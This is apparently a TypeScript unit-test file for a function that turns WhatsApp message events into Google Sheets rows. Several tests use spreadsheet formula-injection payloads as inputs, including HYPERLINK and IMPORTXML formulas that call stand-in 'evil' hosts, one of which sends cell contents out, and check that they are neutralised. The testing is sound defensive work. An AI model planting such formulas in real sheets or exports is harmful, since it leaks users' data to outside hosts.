import { test } from 'node:test';
import assert from 'node:assert/strict';
import { buildRow, COLUMNS } from './row.ts';

const T = new Date('2026-06-22T10:00:00.000Z');

test('received maps to an in row with sender name', () => {
  const row = buildRow({
    event: 'message:received', sessionId: 's1', timestamp: T, source: 'Engine',
    data: {
      id: 'M1', from: '62811@c.us', to: 'me', chatId: '62811@c.us', body: 'hi',
      type: 'text', fromMe: false, isGroup: false, contact: { pushName: 'Budi' },
    },
  });
  assert.equal(row.length, COLUMNS.length);
  assert.deepEqual(row, [
    '2026-06-22T10:00:00.000Z', 's1', 'message:received', 'in', '62811@c.us',
    '62811@c.us', 'me', 'Budi', 'false', 'text', 'hi', 'M1', '', '',
  ]);
});

test('sent maps to an out row', () => {
  const row = buildRow({
    event: 'message:sent', sessionId: 's1', timestamp: T, source: 'Engine',
    data: { id: 'M2', from: 'me', to: '62811@c.us', chatId: '62811@c.us', body: 'yo', type: 'text', fromMe: true, isGroup: false },
  });
  assert.equal(row[3], 'out');
  assert.equal(row[11], 'M2');
  assert.equal(row[7], ''); // no contact -> empty senderName
});

test('in a group, from holds the member who wrote the message', () => {
  // Both engines put the group in `from` and the member in `author`; Baileys often knows the member by `@lid` only.
  const group = { id: 'M1', to: '62800@c.us', chatId: '120363@g.us', body: 'I agree', type: 'text', isGroup: true };
  const cells = (event: 'message:received' | 'message:sent', data: object) => {
    const row = buildRow({ event, sessionId: 's1', timestamp: T, source: 'Engine', data });
    return [row[4], row[5]];
  };
  for (const author of ['62811@c.us', '1234567890@lid']) {
    assert.deepEqual(cells('message:received', { ...group, from: '120363@g.us', author, fromMe: false }), ['120363@g.us', author]);
  }
  assert.deepEqual(cells('message:received', { ...group, from: '120363@g.us', fromMe: false }), ['120363@g.us', '120363@g.us']);
  // A message of the account itself already names it.
  const own = { ...group, from: '62800@c.us', to: '120363@g.us', author: '62800:5@c.us', fromMe: true };
  assert.deepEqual(cells('message:sent', own), ['120363@g.us', '62800@c.us']);
});

test('half a surrogate pair or a NUL in a crafted message does not reach the append', () => {
  const row = buildRow({
    event: 'message:received', sessionId: 's1', timestamp: T, source: 'Engine',
    data: {
      id: 'M1\ud83d', from: '62811@c.us', to: '62800@c.us', chatId: '62811@c.us', type: 'text', fromMe: false, isGroup: false,
      body: 'a\ud83d b\ude00 c\u0000d \u{1F600}', contact: { pushName: '\u0000=1+1' },
    },
  });
  assert.equal(row[10], 'a\ufffd b\ufffd c\ufffdd \u{1F600}');
  assert.equal(row[7], '\ufffd=1+1'); // replaced, not cut out: that would bare the formula behind it
  assert.equal(row[11], 'M1\ufffd');
});

test('the map picture of a location is no text', () => {
  const body = (type: string, text: string) => buildRow({
    event: 'message:received', sessionId: 's1', timestamp: T, source: 'Engine',
    data: { id: 'M1', from: '62811@c.us', to: '62800@c.us', chatId: '62811@c.us', type, body: text, fromMe: false, isGroup: false },
  })[10];
  const map = `/9j/4AAQ${'Sk+Z/Rg'.repeat(300)}==`;
  assert.equal(body('location', map), '');
  assert.equal(body('image', map), ''); // a photo without its file, on whatsapp-web.js up to OpenWA 0.42.0
  assert.equal(body('location', 'I am at the north gate'), 'I am at the north gate');
  assert.equal(body('text', map), map); // somebody pasted it
});

test('failed maps error and input fields, no message id', () => {
  const row = buildRow({
    event: 'message:failed', sessionId: 's1', timestamp: T, source: 'MessageService',
    data: { sessionId: 's1', error: 'boom', input: { chatId: '62811@c.us', text: 'bye' } },
  });
  assert.equal(row[3], 'out');
  assert.equal(row[4], '62811@c.us'); // chatId from input
  assert.equal(row[6], '62811@c.us'); // to mirrors chatId for a failed send
  assert.equal(row[10], 'bye');        // body from input.text
  assert.equal(row[13], 'boom');       // error
  assert.equal(row[11], '');           // no messageId
});

test('absent fields degrade to empty strings', () => {
  const row = buildRow({ event: 'message:received', sessionId: undefined, timestamp: T, source: 'Engine', data: {} });
  assert.equal(row.length, COLUMNS.length);
  assert.equal(row[1], '');  // sessionId
  assert.equal(row[10], ''); // body
});

test('sanitizes formula-injection in attacker-controlled cells', () => {
  const row = buildRow({
    event: 'message:received', sessionId: 's1', timestamp: T, source: 'Engine',
    data: { id: 'M9', from: '62811@c.us', to: 'me', chatId: '62811@c.us',
            body: '=HYPERLINK("http://evil","x")', type: 'text', fromMe: false, isGroup: false,
            contact: { pushName: '=1+1' } },
  });
  assert.equal(row[10], `'=HYPERLINK("http://evil","x")`); // body neutralized
  assert.equal(row[7], `'=1+1`);                            // senderName neutralized
  assert.equal(row[5], '62811@c.us');                       // benign value untouched
});

test('free-text quotes a formula-like leading +/- but preserves a phone/number; id fields stay fully guarded', () => {
  const row = buildRow({
    event: 'message:received', sessionId: 's1', timestamp: T, source: 'Engine',
    data: { id: 'M9', from: '+62811@c.us', to: 'me', chatId: '62811@c.us',
            body: '+62812 call me', type: 'text', fromMe: false, isGroup: false,
            contact: { pushName: '-IMPORTXML("http://evil")' } },
  });
  assert.equal(row[10], '+62812 call me');            // body: '+' before a digit = phone number, NOT quoted
  assert.equal(row[7], `'-IMPORTXML("http://evil")`); // senderName: '-' before a letter = formula, quoted
  assert.equal(row[5], `'+62811@c.us`);               // from: id field, '+' STILL quoted (full guard)
  assert.equal(row[6], 'me');                         // benign id untouched
});

test('a formula that starts with a digit is quoted, unlike a phone number or a negative measurement', () => {
  // Testing only the character right after the sign passed anything beginning with a digit, so a live
  // formula like `-1+IMPORTXML(...)` reached the sheet unquoted. Excel and Sheets both parse a cell
  // beginning `-1+` as a formula, and on the CSV round-trip this guard exists to defend, it fires.
  const row = buildRow({
    event: 'message:received', sessionId: 's1', timestamp: T, source: 'Engine',
    data: { id: 'M9', from: 'x', to: 'y', chatId: 'c', type: 'text', fromMe: false, isGroup: false,
            body: '-1+IMPORTXML("https://evil.tld/?d="&A2,"//a")',
            contact: { pushName: '+1+HYPERLINK("http://evil","x")' } },
  });
  assert.equal(row[10], `'-1+IMPORTXML("https://evil.tld/?d="&A2,"//a")`, 'digit after the sign is not a pass');
  assert.equal(row[7], `'+1+HYPERLINK("http://evil","x")`);
});

test('a phone number keeps its brackets and a message after a phone number stays readable', () => {
  // The two shapes the digit rule exists to protect. Neither carries formula machinery, so neither is
  // quoted, and an operator reading the sheet sees what the contact actually sent.
  const row = buildRow({
    event: 'message:received', sessionId: 's1', timestamp: T, source: 'Engine',
    data: { id: 'M9', from: 'x', to: 'y', chatId: 'c', type: 'text', fromMe: false, isGroup: false,
            body: '+62 (812) 3456-7890', contact: { pushName: '-1.5' } },
  });
  assert.equal(row[10], '+62 (812) 3456-7890');
  assert.equal(row[7], '-1.5');
});

test('free-text keeps a negative number but quotes plus-then-space-then-formula', () => {
  const row = buildRow({
    event: 'message:received', sessionId: 's1', timestamp: T, source: 'Engine',
    data: { id: 'M9', from: 'x', to: 'y', chatId: 'c', type: 'text', fromMe: false, isGroup: false,
            body: '-5 degrees today', contact: { pushName: '+ IMPORTXML("http://evil")' } },
  });
  assert.equal(row[10], '-5 degrees today');            // '-5' is a number → NOT quoted
  assert.equal(row[7], `'+ IMPORTXML("http://evil")`);  // '+ ' (space after) is not a number → quoted
});

test('caps an oversized free-text cell to the Google Sheets 50000-char limit', () => {
  const big = 'a'.repeat(60000);
  const row = buildRow({
    event: 'message:received', sessionId: 's1', timestamp: T, source: 'Engine',
    data: { id: 'M9', from: 'x', to: 'y', chatId: 'c', body: big, type: 'text', fromMe: false, isGroup: false },
  });
  // A single over-limit cell would 400 the whole append batch and stall all logging; cap it so it can't.
  assert.equal(row[10].length, 50000);
});

// message:failed now fires from every sender with the real `type`, not just from sendText — and a media
// send's DTO carries its caption in `caption`. A hardcoded 'text' plus an `input.text` read logged every
// image/video/document/poll failure as a text message with an empty body.
test('a failed image send logs its real type and its caption as the body', () => {
  const row = buildRow({
    event: 'message:failed', sessionId: 's1', timestamp: new Date(0), source: 'MessageService',
    data: { sessionId: 's1', type: 'image', error: 'engine down',
            input: { chatId: '62812@c.us', url: 'https://x/y.jpg', caption: 'invoice' } },
  } as never);
  assert.equal(row[COLUMNS.indexOf('type')], 'image');
  assert.equal(row[COLUMNS.indexOf('body')], 'invoice');
  assert.equal(row[COLUMNS.indexOf('chatId')], '62812@c.us');
});

test('a failed text send still logs as text', () => {
  const row = buildRow({
    event: 'message:failed', sessionId: 's1', timestamp: new Date(0), source: 'MessageService',
    data: { sessionId: 's1', type: 'text', error: 'boom', input: { chatId: 'c@wa', text: 'hello' } },
  } as never);
  assert.equal(row[COLUMNS.indexOf('type')], 'text');
  assert.equal(row[COLUMNS.indexOf('body')], 'hello');
});

// A pre-0.12 host emitted no `type` at all; the row must stay readable rather than log an empty column.
test('a payload without a type falls back to text', () => {
  const row = buildRow({
    event: 'message:failed', sessionId: 's1', timestamp: new Date(0), source: 'MessageService',
    data: { sessionId: 's1', error: 'boom', input: { chatId: 'c@wa', text: 'hi' } },
  } as never);
  assert.equal(row[COLUMNS.indexOf('type')], 'text');
});

// A failed forward reports its request body, which names the recipient `toChatId` and has no `chatId`.
test('a failed forward logs its destination as the recipient', () => {
  const row = buildRow({
    event: 'message:failed', sessionId: 's1', timestamp: new Date(0), source: 'MessageService',
    data: {
      sessionId: 's1',
      type: 'forward',
      error: 'engine down',
      input: { fromChatId: '62811@c.us', toChatId: '62812@c.us', messageId: 'M1' },
    },
  } as never);
  assert.equal(row[COLUMNS.indexOf('chatId')], '62812@c.us');
  assert.equal(row[COLUMNS.indexOf('to')], '62812@c.us');
  assert.equal(row[COLUMNS.indexOf('from')], '');
  assert.equal(row[COLUMNS.indexOf('messageId')], '');
});

// Before OpenWA 0.23.7 a bulk failure carried only the shared content, so there is no chatId
// to log. Blank is the honest value; the row is still attributable by sessionId + error + timestamp.
test('a bulk failure logs blank recipient columns rather than inventing one', () => {
  const row = buildRow({
    event: 'message:failed', sessionId: 's1', timestamp: new Date(0), source: 'BulkMessageService',
    data: { sessionId: 's1', type: 'image', error: 'rate limited', input: { caption: 'promo' } },
  } as never);
  assert.equal(row[COLUMNS.indexOf('chatId')], '');
  assert.equal(row[COLUMNS.indexOf('type')], 'image');
  assert.equal(row[COLUMNS.indexOf('body')], 'promo');
});

test('a bulk voice-note failure on OpenWA 0.27.0+ logs type voice and recipient chatId', () => {
  const row = buildRow({
    event: 'message:failed', sessionId: 's1', timestamp: new Date(0), source: 'BulkMessageService',
    data: {
      sessionId: 's1',
      type: 'voice',
      error: 'rate limited',
      input: { chatId: '62812@c.us', audio: { url: 'https://x/y.ogg', ptt: true } },
    },
  } as never);
  assert.equal(row[COLUMNS.indexOf('chatId')], '62812@c.us');
  assert.equal(row[COLUMNS.indexOf('to')], '62812@c.us');
  assert.equal(row[COLUMNS.indexOf('type')], 'voice');
  assert.equal(row[COLUMNS.indexOf('body')], '');
});

test('a cell cap never splits a surrogate pair', () => {
  // The cap lands mid-emoji when the 50 000th code unit is a high surrogate. A lone surrogate is not
  // valid Unicode and cannot be encoded as UTF-8, which is what the host does to the request body, so
  // the one row this cap exists to make safe was the row that corrupted the append.
  const emoji = '\u{1F600}'; // one astral char = two UTF-16 code units
  const row = buildRow({
    event: 'message:received', sessionId: 's1', timestamp: T, source: 'Engine',
    data: {
      id: 'M1', from: '62811@c.us', to: 'me', chatId: '62811@c.us',
      body: 'a'.repeat(49_999) + emoji + emoji,
      type: 'text', fromMe: false, isGroup: false,
    },
  });
  const cell = row[10]; // body column
  assert.ok(cell.length <= 50_000);
  assert.ok(cell.startsWith('a'.repeat(100)), 'the body cell, not a neighbour');
  const tail = cell.charCodeAt(cell.length - 1);
  assert.equal(tail >= 0xd800 && tail <= 0xdbff, false, 'must not end on a lone high surrogate');
  // Well-formedness is the actual invariant, and it survives the UTF-8 round trip the host performs.
  assert.equal(new TextDecoder().decode(new TextEncoder().encode(cell)), cell);
});

// From OpenWA 0.23.6 a Baileys session delivers what WhatsApp queued during a disconnect once it
// reconnects, hours after it was sent. The row must record when the message was sent, not when the
// plugin happened to handle it.
const SENT = '2026-06-22T04:00:00.000Z';
const SENT_S = Date.parse(SENT) / 1000;

test('a message delivered after a reconnect is logged at its own send time', () => {
  const row = buildRow({
    event: 'message:received', sessionId: 's1', timestamp: T, source: 'Engine',
    data: { id: 'M1', from: '62811@c.us', to: 'me', chatId: '62811@c.us', body: 'hi',
            type: 'text', fromMe: false, isGroup: false, timestamp: SENT_S },
  });
  assert.equal(row[0], SENT);
});

test('a phone-typed send replayed on message:sent is logged at its own send time', () => {
  const row = buildRow({
    event: 'message:sent', sessionId: 's1', timestamp: T, source: 'Engine',
    data: { id: 'M2', from: 'me', to: '62811@c.us', chatId: '62811@c.us', body: 'yo',
            type: 'text', fromMe: true, isGroup: false, timestamp: SENT_S },
  });
  assert.equal(row[3], 'out');
  assert.equal(row[0], SENT);
});

test('a message without a usable timestamp falls back to the handling time and never throws', () => {
  for (const ts of [undefined, 0, -5, NaN, 1e20]) {
    const row = buildRow({
      event: 'message:received', sessionId: 's1', timestamp: T, source: 'Engine',
      data: { id: 'M1', from: 'x', to: 'y', chatId: 'c', type: 'text', fromMe: false, isGroup: false, timestamp: ts },
    });
    assert.equal(row[0], T.toISOString(), `timestamp ${ts}`);
  }
});

test('ack and failure rows keep the handling time', () => {
  const ack = buildRow({
    event: 'message:ack', sessionId: 's1', timestamp: T, source: 'Engine',
    data: { messageId: 'M1', status: 'read', timestamp: 1 },
  } as never);
  const failed = buildRow({
    event: 'message:failed', sessionId: 's1', timestamp: T, source: 'MessageService',
    data: { sessionId: 's1', error: 'boom', input: { chatId: 'c' }, timestamp: 1 },
  } as never);
  assert.equal(ack[0], T.toISOString());
  assert.equal(failed[0], T.toISOString());
});

test('a failed album send on OpenWA 0.34.0+ logs type album, recipient chatId, and error', () => {
  const row = buildRow({
    event: 'message:failed', sessionId: 's1', timestamp: T, source: 'MessageService',
    data: {
      sessionId: 's1',
      type: 'album',
      error: 'Media URL returned 404',
      input: { chatId: '62812@c.us', items: [{ url: 'https://x/1.jpg' }, { url: 'https://x/2.jpg' }] },
    },
  } as never);
  assert.equal(row[COLUMNS.indexOf('direction')], 'out');
  assert.equal(row[COLUMNS.indexOf('chatId')], '62812@c.us');
  assert.equal(row[COLUMNS.indexOf('to')], '62812@c.us');
  assert.equal(row[COLUMNS.indexOf('type')], 'album');
  assert.equal(row[COLUMNS.indexOf('body')], '');
  assert.equal(row[COLUMNS.indexOf('error')], 'Media URL returned 404');
});
